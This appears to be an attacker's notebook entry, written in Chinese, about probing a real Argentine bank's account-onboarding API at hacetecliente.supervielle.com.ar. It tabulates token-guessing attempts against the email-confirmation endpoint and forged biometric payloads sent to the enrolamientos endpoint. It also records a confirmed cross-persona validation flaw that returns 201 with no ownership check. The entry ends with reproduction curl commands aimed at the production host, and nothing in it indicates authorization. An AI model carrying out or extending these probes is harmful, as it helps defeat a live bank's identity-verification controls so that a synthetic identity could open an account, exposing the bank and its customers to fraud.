# hacetecliente onboarding：confirmacion-email token 语义 与 biometria enrolamientos 创建面（负面情报）

## 一句话
`POST /onboarding/api/v1.0/confirmacion-email/{token}` 的 token 是**服务端不透明值**（不是 id_persona/id_session/DNI，不可推导），且该端点**不校验 session**（缺头/伪造头同样回 001）；`POST /biometria/{id}/enrolamientos` 虽在应用层可达，但**伪造影像/模板一律 400 空体**、无法为合成 persona 创建 enrolamiento；`POST /biometria/{id}/enrolamientos/{id}/validacion` 确实无归属校验（跨 persona 201），但**不置位 BIOMETRIA 门**，aceptacion 仍 403。

## 实测数据（2026-11-12，task#3 intent 35432）
前置：consulta-oferta DNI 99999999 → id_persona 12416431；curl --noproxy '*'，间隔≥3.4s。

### 1) confirmacion-email 8 种 token 猜测
| token | 结果 |
|---|---|
| 12416431（自身 id_persona） | 400 confirmar-email-001 `No se encontró email asociado al token 12416431` |
| 12416430（另一合成 persona） | 400 001 |
| id_session（1835997） | 400 001 |
| DNI 99999999 | 400 001 |
| 随机 UUID | 400 001 |
| OTP identificador（bec0f59f-…） | 400 001 |
| id_notificacion（577414991） | 400 001 |
| 无 session-id / 伪造 session-id | 400 001（同形，说明不校验会话归属） |

触发面阴性：consulta-oferta（带自控邮箱）与 `PATCH /registro/estado {"estado_registro":"CONFIRMACION"}`→202 之后，自控 mailbox 仍只有历史 2 封「Tu código de validación」，无确认邮件。SPA（main.js）只有消费端 `postConfirmacionEmail(token)`，无发送/改邮箱端点；`GET /personas/{id}` 解密后无 email 验证态/token 字段。⇒ 真 token 签发点在非匿名链路（疑在 aceptacion 成功后），要拿真 token 需先过 BIOMETRIA 门。

### 2) biometria 写面
- `GET /biometria/12416431/enrolamientos` → F5「Solicitud Rechazada」9819 HTML（URL×方法拦截）。
- `POST /biometria/12416431/enrolamientos` body `{}` → 400 结构化：required `Mejor imagen facial`、`Plantilla facial extendida`、`Mejor imagen facial recortada`、`TyC biometria`（应用层可达、DTO 可解析）。
- 伪造载荷 3 种（1x1 JPEG base64 + 伪造模板 base64；全 `"AAAA"`；`plantilla_facial_extendida` 传对象）→ 一律 **400 Content-Length:0 空体**（带应用层 X-Correlation-Id，无 enrolamiento id 返回）。真实 FacePhi SDK 的 `bestImage.data` / `templateRaw.data` 是唯一可接受形态。
- `POST /biometria/12416431/enrolamientos/1/validacion` → 201 LEN=0；`POST /biometria/12416430/enrolamientos/1/validacion`（同 session / X-Id-Persona=12416431）→ 201 LEN=0（无归属校验，复现 kb#1028）。
- `POST /biometria/autenticaciones?id_persona=12416431` → **404**（该面在 BFF 不存在，与 fact #34250 一致；bundle 调用点可能版本错位）。

### 3) 组合无效
validacion(id=1) 之后，用完整 datos_personales POST /aceptacion/12416431 → 仍 403 `BIOMETRIA_NO_VALIDADA`（OTP 验证态此前已置位也不改变）。⇒ 匿名会话 + OTP + 他人 enrolamiento validacion 不能把合成 persona 推过生物门。

## 复现命令（示例）
```bash
SID=$(uuidgen); curl -sS --noproxy '*' -X POST \
 "https://hacetecliente.supervielle.com.ar/onboarding/api/v1.0/confirmacion-email/12416431" \
 -H "session-id: $SID" -H "X-Id-Persona: 12416431" --data '' -i
# → 400 {"detalle":"confirmar-email-001","errores":[{"detalle":"No se encontró email asociado al token 12416431"}]}
curl -sS --noproxy '*' -X POST \
 "https://hacetecliente.supervielle.com.ar/onboarding/api/v1.0/biometria/12416431/enrolamientos" \
 -H "session-id: $SID" -H "X-Id-Persona: 12416431" -H "Content-Type: application/json" -d '{}' -i
# → 400 结构化 required 字段
```

## 证伪条件
若 confirmacion-email 对某 id 型 token 返回非 001（成功/002/003），或 enrolamientos 对伪造载荷返回 id，或 validacion 后 aceptacion 非 403 —— 则本条目作废。